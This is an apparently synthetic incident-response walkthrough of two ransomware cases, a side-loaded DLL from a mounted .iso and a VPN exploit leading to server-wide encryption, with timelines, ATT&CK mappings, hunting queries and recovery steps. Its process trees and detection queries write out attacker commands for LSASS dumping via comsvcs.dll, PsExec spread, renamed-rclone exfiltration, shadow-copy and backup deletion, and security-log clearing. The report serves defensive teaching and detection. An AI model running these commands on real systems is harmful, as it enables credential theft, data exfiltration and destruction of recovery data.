# Incident Report & End-to-End IR Walkthrough: Dual Ransomware Scenarios (`INC-2026-0512`)

- **Incident ID:** `INC-2026-0512` (Two-Scenario Comparative Reconstruction)
- **Severity:** `Critical – P1` (Scenario A: Isolated User Endpoint · Scenario B: Production Payment/Settlement Outage + Confirmed Double Extortion)
- **Category:** Ransomware — **No `WINWORD.EXE` / No `powershell.exe` Execution**
- **Scenario A (Normal User Laptop):** `FIN-LAP-0388` (`10.20.14.88`, `CORP\a.sharma`) — **SEO-Poisoned `.iso` Container → Signed-Binary DLL Side-Loading**
- **Scenario B (Critical Prod Servers):** `PAY-APP-004` (`10.20.40.4`), `DB-SETTLE-001` (`10.20.50.1`), `DC01` (`10.20.1.10`) — **Unpatched Edge SSL-VPN CVE → `comsvcs.dll` LSASS Dump → Renamed `rclone.exe` Exfiltration → `PsExec` Mass Detonation**
- **Primary Stack:** CrowdStrike Falcon (CQL & RTR) · Splunk ES · Sysmon (`1–26`) · Windows EVTX (`4624/4648/4662/4672/4688/4769/5136/5145/7045/1102`) · `VHDMP` · NGFW/Proxy/DNS/Zeek · M365/OneDrive `CloudAppEvents` · VPN/PAM/SQL Audit
- **Framework Alignment:** Lockheed Martin Cyber Kill Chain · MITRE ATT&CK Enterprise · NIST SP 800-61r2 (PICERL) · CERT-In 6-Hour Reporting SLA
- **Status:** Contained, Scoped, Preserved, Clean-Room Recovered & Detection-Engineered

> [!IMPORTANT]
> **Disclosure & Integrity Note:** This is a **synthetic, technically realistic P1 ransomware reconstruction** built for portfolio demonstration and Senior/Lead IR interview preparation. All hostnames (`FIN-LAP-0388`, `PAY-APP-004`, `DB-SETTLE-001`, `DC01`, `VPN-GW-01`), usernames (`a.sharma`, `svc_deploy`, `svc_sqladmin`), IPs (`198.51.100.0/24` / `203.0.113.0/24` per RFC 5737), domains (`*-example[.]com`), and log snippets are illustrative and **do not** represent real employer or client telemetry. Every external indicator is defanged (`[.]`).

---

## 1. Executive Summary (Compare Both Scenarios in 60 Seconds)

This report documents two distinct, real-world ransomware intrusions designed to show how **initial access, process attribution, containment trade-offs, legal escalation, and recovery** change dramatically between a **standard user laptop** and **critical production servers**—without relying on the textbook `WINWORD.EXE → powershell.exe` phishing macro chain.

- **Scenario A — `FIN-LAP-0388` (User Endpoint):** A Finance user (`CORP\a.sharma`, standard non-admin) downloaded a fake PDF converter (**`TaxPDF_Pro.iso`**) from an SEO-poisoned ad. Mounting the `.iso` bypassed classic Mark-of-the-Web prompts and launched a **legitimately signed `TaxPDF.exe`** that **DLL side-loaded** an unsigned malicious **`E:\version.dll`**. The loader dropped `syshelper.exe`, wrote `HKCU\...\Run\TaxUpdater`, beaconed over HTTPS (`198.51.100[.]74:443`), and attempted `vssadmin.exe delete shadows /all /quiet` (**which failed with Access Denied because the user lacked local admin**—proving non-elevation while still firing CrowdStrike's Critical IOA!). Local user files were encrypted to `.locked`, `README_RESTORE.txt` was dropped, and **12 `.locked` files auto-synced to OneDrive**. Contained immediately via Falcon isolation (no reboot), verified zero mapped-share or lateral spread, preserved artifacts, reset credentials/tokens, rolled back OneDrive via Version History, reimaged, and issued a loaner laptop in ~2 hours.
- **Scenario B — `PAY-APP-004` & `DB-SETTLE-001` (Critical Prod Servers):** Across a **4-day dwell window**, an attacker exploited an unpatched pre-auth CVE on internet-facing **`VPN-GW-01`**, extracted cached **`svc_deploy`** credentials, pivoted via RDP (`TCP/3389`) to `PAY-APP-004`, ran AD discovery (`nltest`, `net`, `adfind`), dumped **`lsass.exe`** via signed **`rundll32.exe comsvcs.dll, MiniDump`**, moved laterally over SMB to `DB-SETTLE-001`, staged **`18 GB`** with `7z.exe`, and exfiltrated it via a **renamed `rclone.exe` (`svchost_upd.exe`)** to `198.51.100[.]210:443` (**double extortion confirmed**). On Day 4, **`PsExec` (`PSEXESVC.exe` — EID `7045`)** pushed `locker.exe`, stopped `MSSQLSERVER`/`VeeamBackupSvc`, wiped recovery (`vssadmin`, `wbadmin`, `bcdedit`), cleared the Security log (`wevtutil cl Security` — EID `1102`), encrypted data volumes to `.enc`, dropped `RECOVER_FILES.txt`, and triggered APM `HTTP 503` outages. Contained via **P1 War Room**, **backup isolation first**, Falcon network isolation + east-west NGFW block, Tier-0 DC (`4662` DCSync) audit, 30-day exfil hunt, **CERT-In 6-hour clock**, Cyber Insurance/Legal engagement, and **clean-room staged restore (`AD → VPN → DB → App`)**.

---

## 2. Side-by-Side Comparison Matrix

| Dimension | Scenario A: `FIN-LAP-0388` (User Laptop) | Scenario B: `PAY-APP-004` / `DB-SETTLE-001` (Critical Servers) |
| :--- | :--- | :--- |
| **Primary Risk** | Local files + mapped Finance SMB shares + OneDrive sync | Payment/settlement outage, customer impact, regulatory breach |
| **Initial Access** | SEO-poisoned ad → `TaxPDF_Pro.iso` browser download | Unpatched edge SSL-VPN (`VPN-GW-01`) CVE → `svc_deploy` creds |
| **Execution Trick** | **DLL Side-Loading** (signed `TaxPDF.exe` + unsigned `E:\version.dll`) | **`comsvcs.dll` LSASS dump** + **`PsExec` (`PSEXESVC.exe`)** |
| **Privilege Level** | Medium (standard user) → `vssadmin` **failed (Access Denied)** | `SYSTEM` / `svc_sqladmin` → `vssadmin`/`wbadmin`/`bcdedit` **succeeded** |
| **Dwell Time** | ~4 minutes (download → encryption) | **4 days** (Day 1 VPN → Day 2 LSASS → Day 3 exfil → Day 4 lock) |
| **Exfiltration?** | No external exfil (12 OneDrive `.locked` syncs) | **YES — `18 GB` via renamed `rclone.exe` (`svchost_upd.exe`)** |
| **Containment Call** | Isolate immediately in Falcon (no approval delay) | P1 War Room + **sever backups FIRST** + isolate + NGFW east-west deny |
| **Legal / Regulatory** | IT Manager + Security Lead + HR/User coaching | **CISO, Legal, PR, BCP/DR, Cyber Insurer, CERT-In 6-hr SLA** |
| **AD / `KRBTGT` Check** | Confirm standard user only, no LSASS/admin hit | Full Tier-0 audit (`4662` DCSync, `5136/5137` GPO, double-`KRBTGT` criteria) |
| **Recovery Path** | Golden-image reimage + OneDrive Version History (~2 hrs) | **Clean-room staged restore** (`AD → VPN → DB → App`) |

---

# Part I — Scenario A: Normal User Laptop (`FIN-LAP-0388`)

## 3. Metadata & Scope (`FIN-LAP-0388`)

| Field | Value |
| :--- | :--- |
| **Host / IP / OS** | `FIN-LAP-0388` · `10.20.14.88` · Windows 11 Enterprise |
| **User / Privilege** | `CORP\a.sharma` (Finance Analyst — **Standard User, Medium Integrity**) |
| **Malware Artifacts** | `TaxPDF_Pro.iso` · `E:\TaxPDF.exe` (signed) · `E:\version.dll` (unsigned) · `%LOCALAPPDATA%\Temp\syshelper.exe` |
| **Persistence / Note** | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\TaxUpdater` · `README_RESTORE.txt` · `*.locked` |
| **C2 Indicators** | `sync-taxcdn-example[.]com` → `198.51.100[.]74:443` · Download site: `taxpdf-tools-example[.]com` |
| **Trigger** | CrowdStrike Falcon Critical IOA (`vssadmin` + mass rename) + Helpdesk user chat |
| **Blast Radius** | Local `C:\Users\a.sharma\` + 12 OneDrive-synced `.locked` files · **0 mapped SMB files hit** |

## 4. Minute-by-Minute Timeline (`FIN-LAP-0388`, UTC)

| Time | Source / Telemetry | Event | Why Controls Missed / IR Significance |
| :--- | :--- | :--- | :--- |
| `10:12:05` | Proxy / Chrome | User clicks SEO-poisoned ad `taxpdf-tools-example[.]com` | Newly registered domain not yet categorized as malicious |
| `10:12:48` | Proxy / Sysmon `11, 15` | `chrome.exe` downloads `TaxPDF_Pro.iso` (34 MB) with `Zone.Identifier` | Bypassed email gateway entirely; `.iso` masked inner payload |
| `10:13:19` | `VHDMP/Operational 1` | `explorer.exe` mounts `.iso` as virtual drive **`E:\`** | Inner files inside mounted `.iso` bypassed classic MotW prompts |
| `10:13:31` | Sysmon `1, 7` | Signed `E:\TaxPDF.exe` loads unsigned **`E:\version.dll`** | DLL search-order hijack (**DLL Side-Loading**); trusted parent signature |
| `10:13:44` | Sysmon `11, 13, 22, 3` | Drops `syshelper.exe`, sets `HKCU\...\Run\TaxUpdater`, beacons `198.51.100[.]74:443` | Standard user can write `%LOCALAPPDATA%` & `HKCU`; outbound `443` allowed |
| `10:14:10` | `4688` / Sysmon `1` / Falcon | `cmd.exe /c vssadmin.exe delete shadows /all /quiet` (**Exit Code `1` — Access Denied**) | Fired **Critical IOA** even though non-admin rights preserved shadow copies! |
| `10:14:18` | Falcon `FileWritten` / M365 | Encrypts `C:\Users\a.sharma\*` → `*.locked`, drops `README_RESTORE.txt`, OneDrive syncs 12 files | Standard user does **not** need admin rights to encrypt owned/synced files |
| `10:16:00` | Falcon + Helpdesk | Critical alert hits SOC + user ticket (*"Excel files turned `.locked`"*) | **T+0 response starts** |
| `10:19:00` | Falcon RTR / Console | **Host network-isolated (no reboot)** + RAM/evidence capture begun | Stops C2 & mapped-share encryption while preserving volatile artifacts |
| `10:26:00` | File Server `5145` / M365 | Confirmed **0 SMB share encryptions**; **12 OneDrive files** flagged for rollback | Bounded blast radius fast |
| `10:40:00` | Falcon CQL / Entra | Fleet IOC sweep (**0 other hits**); reset creds & `Revoke-MgUserSignInSession` | Verified isolated single-host incident |
| `12:15:00` | IT / M365 | Reimaged from golden image, restored 12 OneDrive versions, issued loaner | Returned user to clean productivity (~2 hrs) |

## 5. Process Tree (`FIN-LAP-0388`)

```text
[SYSTEM] C:\Windows\System32\wininit.exe
 └── [Medium Integrity | CORP\a.sharma] C:\Windows\explorer.exe (PID 4120)
      │
      ├── chrome.exe (PID 5308)
      │    └── Downloads TaxPDF_Pro.iso  ──[Sysmon 11 + Sysmon 15: Zone.Identifier MotW]──> Downloads\
      │         └── [User double-clicks .iso → Windows mounts virtual drive E:\]  ──[VHDMP/Operational EID 1]
      │
      └── E:\TaxPDF.exe (PID 6844)  [VALID SIGNATURE — Legitimate signed binary]
           │
           ├── [DLL LOAD] E:\version.dll  ──[Sysmon 7: UNSIGNED DLL from virtual drive!]  ◀── EXECUTION HIJACK
           │    ├── [FILE DROP]  %LOCALAPPDATA%\Temp\syshelper.exe  ──[Sysmon 11]
           │    ├── [PERSIST]    HKCU\Software\Microsoft\Windows\CurrentVersion\Run\TaxUpdater  ──[Sysmon 13 / AsepValueUpdate]
           │    └── [DNS + C2]   sync-taxcdn-example[.]com → 198.51.100[.]74:443  ──[Sysmon 22 + Sysmon 3]
           │
           └── C:\Users\a.sharma\AppData\Local\Temp\syshelper.exe (PID 7216)  [Medium Integrity — NOT Elevated]
                ├── cmd.exe /c vssadmin.exe delete shadows /all /quiet (PID 7304)
                │    └── vssadmin.exe (PID 7340)  ──[4688 / Sysmon 1]  ◀── CRITICAL IOA! (Access Denied — no local admin)
                │
                ├── [MASS ENCRYPTION] Encrypts C:\Users\a.sharma\* → *.locked  ──[Falcon FileWritten burst]
                ├── [RANSOM NOTE]     Writes README_RESTORE.txt (Desktop + Documents)
                └── [CLOUD SYNC]      OneDrive.exe (PID 4980) syncs 12 *.locked files  ──[CloudAppEvents]
```

## 6. Cyber Kill Chain + MITRE ATT&CK + Telemetry (`FIN-LAP-0388`)

| Kill Chain Phase | Attacker Action | MITRE ATT&CK | Exact Log / Telemetry Proof |
| :--- | :--- | :--- | :--- |
| **1. Reconnaissance** | Researched popular Finance/tax utility search keywords for malvertising. | `T1589` / `T1598` | External prior to click; passive DNS / TI lookup on ad domain |
| **2. Weaponization** | Bundled signed `TaxPDF.exe` + malicious `version.dll` + `syshelper.exe` inside `.iso`. | `T1587.001` / `T1027` | Sandbox detonation, PE export inspection, SHA256 hash |
| **3. Delivery** | SEO-poisoned ad led `chrome.exe` to download `TaxPDF_Pro.iso`. | `T1189` · `T1553.005` | Proxy HTTP GET, Chrome History, **Sysmon `11` & `15`**, **`VHDMP 1`** |
| **4. Exploitation** | User ran signed `E:\TaxPDF.exe`, hijacking DLL load order via `E:\version.dll`. | `T1204.002` · `T1574.001` | **Sysmon `7`** (unsigned DLL loaded from `E:\` by signed binary) |
| **5. Installation** | Dropped `syshelper.exe` to `%LOCALAPPDATA%\Temp\` + added `HKCU\...\Run\TaxUpdater`. | `T1547.001` | **Sysmon `11`**, **Sysmon `13`** / Falcon `AsepValueUpdate` |
| **6. Command & Control** | HTTPS beacon to `198.51.100[.]74:443` (`sync-taxcdn-example[.]com`). | `T1071.001` | **Sysmon `22`**, **Sysmon `3`**, Falcon `NetworkConnectIP4`, Proxy/Zeek |
| **7. Actions on Objectives** | Attempted VSS delete, encrypted profile to `.locked`, dropped `README_RESTORE.txt`, triggered OneDrive sync. | `T1490` · `T1486` | Falcon IOA, **`4688`/Sysmon `1`**, `FileWritten`, **`5145`/`4663`**, `CloudAppEvents` |

## 7. Queries & Negative Controls (`FIN-LAP-0388`)

```cql
// Falcon CQL 1: Detect unsigned DLL side-loading + dropped loader + persistence on host
#event_simpleName=/(ImageLoad|ProcessRollup2|AsepValueUpdate)/ ComputerName="FIN-LAP-0388"
| (ImageFileName=/(TaxPDF|syshelper|vssadmin)\.exe/i OR FileName=/version\.dll/i OR RegObjectName=/CurrentVersion\\Run/i)

// Falcon CQL 2: Fleet-wide sweep for same ISO, ransom note, hash, or C2
(#event_simpleName=FileWritten TargetFileName=/(README_RESTORE|TaxPDF_Pro\.iso)/i)
  OR (SHA256HashData="<VERSION_DLL_OR_SYSHELPER_SHA256>")
  OR (RemoteAddressIP4="198.51.100.74")
| groupBy([ComputerName, #event_simpleName], function=([count()]))
```

```spl
// Splunk 1: Check mapped Finance file-share encryption & east-west lateral attempts
index=windows (EventCode=5145 OR EventCode=4663) Computer="*FILE-SRV*" IpAddress="10.20.14.88"
| stats count dc(RelativeTargetName) as files_touched by ShareName IpAddress SubjectUserName
index=firewall src_ip="10.20.14.88" dest_port IN (135,139,445,3389,5985,5986) | stats count by dest_ip dest_port action

// Splunk 2: Confirm OneDrive cloud-sync blast radius (M365)
index=m365 sourcetype="CloudAppEvents" AccountUpn="a.sharma@corp-example.com" ActionType IN ("FileModified","FileRenamed")
| where match(ObjectName, "\.locked$") | table _time ActionType ObjectName ClientIPAddress
```

**Negative Controls Verified:** `4698` Scheduled Tasks, `7045` Service Installs, Sysmon `10` LSASS access, `4104` / PS v2 `EngineVersion=2.0`, `4769` `0x17` Kerberoasting, Entra `SigninLogs` token replay, and east-west `445/3389/5985` — **all negative**.

## 8. Containment, Recovery & Permanent Fixes (`FIN-LAP-0388`)

1. **Contain:** Falcon network isolation (**no reboot** — keep RAM intact!) + disable/reset `a.sharma` + `Revoke-MgUserSignInSession` + block domains/IP/hashes across Proxy/DNS/NGFW/Falcon.
2. **Preserve:** Pull `E:\version.dll`, `syshelper.exe`, `README_RESTORE.txt`, sample `.locked` file, RAM capture, and browser history via read-only RTR.
3. **Recover:** **Reimage from golden image** (never rely on AV cleanup after ransomware), roll back the **12 OneDrive files via Version History**, inspect MFA methods & inbox rules, and deliver a clean loaner (~2 hrs).
4. **Harden:** Disable **`.iso`/`.img`/`.vhd` auto-mounting via GPO**, block `.iso` downloads from uncategorized domains, enforce **Falcon Prevent/Kill** for `vssadmin`/mass-rename IOAs, deploy **Defender ASR + WDAC/AppLocker** rules blocking unsigned execution from `%LOCALAPPDATA%`/`%TEMP%`, and deliver non-punitive phishing/malvertising coaching.

---

# Part II — Scenario B: Critical Prod Servers (`PAY-APP-004` & `DB-SETTLE-001`)

## 9. Metadata & Scope (`PAY-APP-004`, `DB-SETTLE-001`, `DC01`)

| Field | Value |
| :--- | :--- |
| **Affected Hosts** | `PAY-APP-004` (`10.20.40.4`, App Server) · `DB-SETTLE-001` (`10.20.50.1`, SQL Server) · Perimeter: `VPN-GW-01` |
| **Tier-0 Audited** | `DC01` (`10.20.1.10`) — checked DCSync (`4662`), GPO (`5136/5137`), rogue DAs (`4720/4728/4732`), `1102` |
| **Compromised Accounts** | `CORP\svc_deploy` (VPN pivot) · `CORP\svc_sqladmin` (harvested via LSASS dump) |
| **Exfil / Double Extortion** | **`18 GB`** DB export staged in `C:\ProgramData\temp.7z` → uploaded via renamed `rclone.exe` (`svchost_upd.exe`) to `198.51.100[.]210:443` |
| **Ransomware / Note** | `C:\ProgramData\locker.exe --shares --threads=16` (via `PSEXESVC.exe`) · `*.enc` · `RECOVER_FILES.txt` |
| **Trigger** | Falcon Critical IOAs (`vssadmin`, `wbadmin`, `bcdedit`, service stops, encryption) + **APM `HTTP 503`** |
| **Regulatory Clock** | **CERT-In 6-hour mandatory reporting SLA** + RBI/PCI-DSS/GDPR data-breach assessment |

## 10. Multi-Day Dwell-Time Timeline (UTC)

| Day / Time | Source / Telemetry | Event | Why Controls Missed / IR Significance |
| :--- | :--- | :--- | :--- |
| **Day 1 — `22:14`** | `VPN-GW-01` logs | Attacker exploits unpatched pre-auth CVE on edge SSL-VPN; grabs cached `svc_deploy` creds | Emergency edge patch SLA slipped; service account lacked MFA/cert restriction |
| **Day 2 — `01:40`** | VPN + `4624` Type `10` | VPN auth (`tunnel_ip 172.30.0.44`) → RDP to `PAY-APP-004` → `nltest`, `net`, `adfind` | Broad VPN→App `3389` access; no after-hours `svc_deploy` alert |
| **Day 2 — `02:05`** | Sysmon `10, 23` | **`rundll32.exe comsvcs.dll, MiniDump`** dumps `lsass.exe` → `d.dmp` → steals `svc_sqladmin`, deletes `d.dmp` | Signed OS binary evaded filename rules; Falcon in *Detect-only* mode on legacy group |
| **Day 3 — `02:30`** | `4624` Type `3`, `5145`, Sysmon `11` | SMB pivot to `DB-SETTLE-001`; `7z.exe` stages **`18 GB`** into `C:\ProgramData\temp.7z` | Missing east-west micro-segmentation on `445/5985` |
| **Day 3 — `03:10`** | Sysmon `3, 22`, NGFW | Renamed **`rclone.exe` (`svchost_upd.exe`)** uploads `18 GB` to `198.51.100[.]210:443`; deletes staging | Direct outbound `TCP/443` allowed from DB VLAN; **confirms Double Extortion!** |
| **Day 4 — `02:45`** | `7045`, `1102`, Falcon, APM | `PsExec` pushes `locker.exe`, stops `MSSQLSERVER`/`VeeamBackupSvc`, wipes VSS/wbadmin/bcdedit, clears Security log (`1102`), encrypts `*.enc`, drops `RECOVER_FILES.txt`, **APM `HTTP 503`** | **T+0 P1 War Room declared** |

## 11. Process Tree (`PAY-APP-004` Pivot → `DB-SETTLE-001` Detonation)

```text
[EDGE PERIMETER] VPN-GW-01 (Unpatched SSL-VPN CVE)
 └── SSL VPN Session: CORP\svc_deploy (tunnel_ip 172.30.0.44)  ──[VPN Logs + NGFW Allow TCP/3389]
      │
      ▼
[HOST 1: PAY-APP-004 (10.20.40.4) — Day 2–4]
[SYSTEM] winlogon.exe
 └── [RDP Type 10 | CORP\svc_deploy] svchost.exe (TermService)  ──[4624 Type 10]
      └── cmd.exe (PID 3180)
           ├── nltest.exe /dclist:corp.local  ──[4688 / Sysmon 1 — Domain Discovery]
           ├── net.exe group "Domain Admins" /domain  ──[4688 / Sysmon 1]
           ├── C:\ProgramData\adfind.exe -f "(objectcategory=person)"  ──[Sysmon 1 + 11]
           │
           ├── [CREDENTIAL THEFT] rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 684 C:\ProgramData\d.dmp full
           │    ├── Reads lsass.exe (PID 684)  ──[Sysmon 10: GrantedAccess 0x1010/0x1FFFFF!]  ◀── CRITICAL HIT
           │    └── Deletes d.dmp  ──[Sysmon 23/26 — Anti-Forensics]
           │
           └── [LATERAL SPREAD] C:\ProgramData\psexec64.exe \\10.20.50.1 -u CORP\svc_sqladmin -s -d cmd.exe
                └── Copies PSEXESVC.exe + locker.exe via \\10.20.50.1\ADMIN$  ──[5145 + Sysmon 3: TCP/445]
                │
                ▼
[HOST 2: DB-SETTLE-001 (10.20.50.1) — Day 3–4]
[SYSTEM] C:\Windows\System32\services.exe (PID 612)
 ├── [DAY 3 — EXFIL STAGING] (under svc_sqladmin session)
 │    ├── 7z.exe a -p<pass> C:\ProgramData\temp.7z D:\SettlementExports\  ──[Sysmon 1 + 11: 18 GB!]
 │    └── C:\ProgramData\svchost_upd.exe (OriginalFileName: rclone.exe) copy temp.7z remote:drop/
 │         └── Outbound 18 GB → 198.51.100[.]210:443  ──[Sysmon 3 + 22 + NGFW Spike!]  ◀── BREACH CONFIRMED
 │
 └── [DAY 4 — DETONATION] PSEXESVC.exe (PID 8812)  ──[Event ID 7045: Service Installed!]
      └── cmd.exe (PID 8896)  [NT AUTHORITY\SYSTEM]
           ├── net.exe stop MSSQLSERVER /y  ──[T1489 — Service Stop]
           ├── net.exe stop VeeamBackupSvc /y  ──[T1489 — Backup Sabotage]
           ├── vssadmin.exe delete shadows /all /quiet  ──[T1490 — SUCCEEDS as SYSTEM!]
           ├── wbadmin.exe delete catalog -quiet  ──[T1490]
           ├── bcdedit.exe /set {default} recoveryenabled No  ──[T1490]
           ├── wevtutil.exe cl Security  ──[Event ID 1102: Audit Log Cleared!]
           └── C:\ProgramData\locker.exe --shares --threads=16  ──[T1486]
                ├── Encrypts D:\MSSQL\*, D:\Exports\*, C:\App\* → *.enc  ──[APM fires HTTP 503!]
                └── Writes RECOVER_FILES.txt across encrypted directories
```

## 12. Cyber Kill Chain + MITRE ATT&CK + Telemetry (Scenario B)

| Kill Chain Phase | Attacker Action | MITRE ATT&CK | Exact Log / Telemetry Proof |
| :--- | :--- | :--- | :--- |
| **1. Reconnaissance** | Mass-scan for exposed SSL-VPN version; internal `nltest`/`net`/`adfind` AD mapping. | `T1595` · `T1018` · `T1069.002` | Perimeter WAF/VPN logs; **`4688`/Sysmon `1`** (`nltest`, `net`, `adfind`) |
| **2. Weaponization** | Prepared VPN exploit, renamed `rclone.exe` (`svchost_upd.exe`), compiled `locker.exe`. | `T1588.001` · `T1036.003` | PE **`OriginalFileName`** metadata, YARA, SHA256 hash |
| **3. Delivery** | Exploited `VPN-GW-01`; staged tools laterally over SMB `ADMIN$`. | `T1190` · `T1133` | VPN exploit/crash logs, anomalous `tunnel_ip`, **`5145`** `ADMIN$` |
| **4. Exploitation** | Extracted `svc_deploy`; dumped `lsass.exe` via signed `comsvcs.dll`. | `T1003.001` · `T1078.002` | **Sysmon `10`** (`rundll32.exe` → `lsass.exe`), **`4624` Type `10`/`3`**, `4648` |
| **5. Installation** | Installed `PSEXESVC.exe` service on targets; checked `DC01` for GPO push. | `T1569.002` · `T1021.002` | **EID `7045`** (`PSEXESVC`), **`5136/5137`** GPO check, Sysmon `11` |
| **6. Command & Control** | Interactive VPN/RDP + outbound `rclone` TLS channel to `198.51.100[.]210:443`. | `T1071.001` · `T1105` | VPN logs, Sysmon `3` & `22`, NGFW, Zeek (`conn.log`/`ssl.log`) |
| **7. Actions on Objectives** | **1)** `7z` + `rclone` exfil (**18 GB**) · **2)** Stop DB/backup + wipe VSS/wbadmin/bcdedit + `1102` clear · **3)** Encrypt `*.enc` + `RECOVER_FILES.txt`. | `T1560.001` · `T1567.002` · `T1489` · `T1490` · `T1070.001` · `T1486` | NGFW byte spike, SQL audit logs, Sysmon `1/11/23`, **`1102`**, Falcon IOA, APM `503` |

## 13. Investigation Queries (Scenario B)

```spl
// 1. Renamed rclone / 7z / comsvcs LSASS dump / recovery sabotage across ALL servers
index=sysmon (OriginalFileName="rclone.exe" OR Image="*7z*.exe" OR CommandLine="*comsvcs*MiniDump*" OR CommandLine="*vssadmin*" OR CommandLine="*bcdedit*" OR CommandLine="*wbadmin*")
| table _time Computer User Image OriginalFileName ParentImage CommandLine | sort 0 _time

// 2. DC01 Tier-0 check: DCSync (excluding $ machine accounts!), GPO tampering, log clears, new privileged accounts
index=windows Computer="DC01*" (EventCode IN (5136,5137,1102,4720,4728,4732)
  OR (EventCode=4662 (Properties="*1131f6aa-9c07-11d1-f79f-00c04fc2dcd2*" OR Properties="*1131f6ad-9c07-11d1-f79f-00c04fc2dcd2*") NOT match(SubjectUserName,"\$$")))
| table _time EventCode SubjectUserName ObjectDN Properties | sort 0 _time

// 3. 30-day double-extortion egress spike hunt (DB & App server VLANs)
index=firewall src_ip IN ("10.20.40.4","10.20.50.1") action="allow"
| stats sum(bytes_sent) as out_bytes by src_ip dest_ip dest_port | where out_bytes > 500000000 | sort - out_bytes
```

```cql
// Falcon CQL: enterprise sweep for comsvcs LSASS dump, PsExec, service stops, and log clears
#event_simpleName=/(ProcessRollup2|ServiceStarted)/
| (CommandLine=/(comsvcs.*minidump|vssadmin|wbadmin|bcdedit|net\s+stop\s+(mssql|veeam)|wevtutil\s+cl)/i OR ServiceName=/PSEXESVC/i)
| groupBy([ComputerName, UserName], function=([count(), collect([CommandLine, ServiceName])]))
```

## 14. End-to-End Handling, Clean-Room Recovery & Permanent Fixes (Scenario B)

1. **P1 War Room & Backup-First Containment (T+0–10 min):**
   - Opened single War Room: **IC (Me)**, DFIR/EDR, AD/IAM, Infra/Backup, DBA/App Owner, CISO, **Legal/Privacy** *(early privilege)*, PR/Comms.
   - **Priority #1:** Severed network & credential paths to `Veeam`/`Commvault`/immutable backups **before anything else**!
   - Isolated `PAY-APP-004` & `DB-SETTLE-001` in Falcon (**did NOT pull power!**) + pushed emergency NGFW deny on east-west `135/139/445/3389/5985/5986`.
2. **Tier-0 AD & Deployment-Tool Audit (T+10–25 min):**
   - Audited `DC01` (`4662`, `5136/5137`, `4720/4728/4732`, `4769` `0x17`, `1102`) and **SCCM/Ansible/CyberArk PAM/RMM** to rule out hijacked enterprise-wide push.
   - Coordinated disabling of `svc_deploy`/`svc_sqladmin` and isolated/patched `VPN-GW-01`.
3. **30-Day Double-Extortion Hunt & Legal/Regulatory Clock (T+25–60 min):**
   - Proved **`18 GB` staged + exfiltrated** via renamed `rclone.exe` → escalated immediately to **Confirmed Data Breach**.
   - Preserved RAM, hashes, ransom note, EVTX, and **immutable VM/disk snapshots** (chain of custody + **Cyber Insurance**).
   - Started **CERT-In 6-hour mandatory reporting clock** (+ RBI/PCI-DSS/GDPR review). Kept **all ransom/extortion decisions strictly with Execs, Legal, Cyber Insurer & Law Enforcement** (IR supplies facts, never negotiates!).
4. **Clean-Room Staged Recovery:**
   - Restored into an **isolated clean room** (never onto the infected VLAN!). Verified backup dates preceded **Day 1 dwell time** (`22:14 UTC`) and scanned with updated EDR/YARA.
   - **Double `KRBTGT` Reset** criteria: execute twice (full AD replication + **≥10-hr TGT interval**) *if* Tier-0/DC compromise is confirmed or cannot be ruled out; otherwise document proof AD stayed clean.
   - **Strict Dependency Order:** **1. Identity (`AD/DNS/PAM`)** → **2. Infrastructure (patched `VPN-GW-01` + ACLs)** → **3. Data (`DB-SETTLE-001` + integrity check)** → **4. App (`PAY-APP-004` golden image + smoke test → cut over)**.
   - Written executive updates every **30–60 minutes**: *Confirmed Facts · Unknowns · ETA · Decisions Needed*.
5. **Permanent Fixes:**
   - **3-2-1-1-0 immutable air-gapped backups** + quarterly clean-room restore drills.
   - **Falcon Prevent + Tamper Protection** enforced across ALL prod servers (eliminate long-lived *Detect-only* exceptions!).
   - **Emergency edge-CVE patch SLA (<24h)**, phishing-resistant VPN MFA/certs, **Tiered AD/PAW + LAPS + Protected Users**, **micro-segmented server VLANs** (no broad `445/3389/5985`), and **outbound egress allowlisting + DLP** blocking `rclone`/unapproved cloud storage.

---

## 15. Linked Detection Rules

- [`detections/sigma/win_iso_dll_sideload_signed_binary.yml`](../detections/sigma/win_iso_dll_sideload_signed_binary.yml) — Detects unsigned DLLs loaded from virtual/removable or user-writable paths (Scenario A).
- [`detections/sigma/win_ransomware_rclone_comsvcs_recovery_wipe.yml`](../detections/sigma/win_ransomware_rclone_comsvcs_recovery_wipe.yml) — Detects `comsvcs.dll MiniDump`, renamed `rclone.exe` via `OriginalFileName`, recovery tampering (`vssadmin`/`wbadmin`/`bcdedit`), and `wevtutil cl Security` (Scenario B).
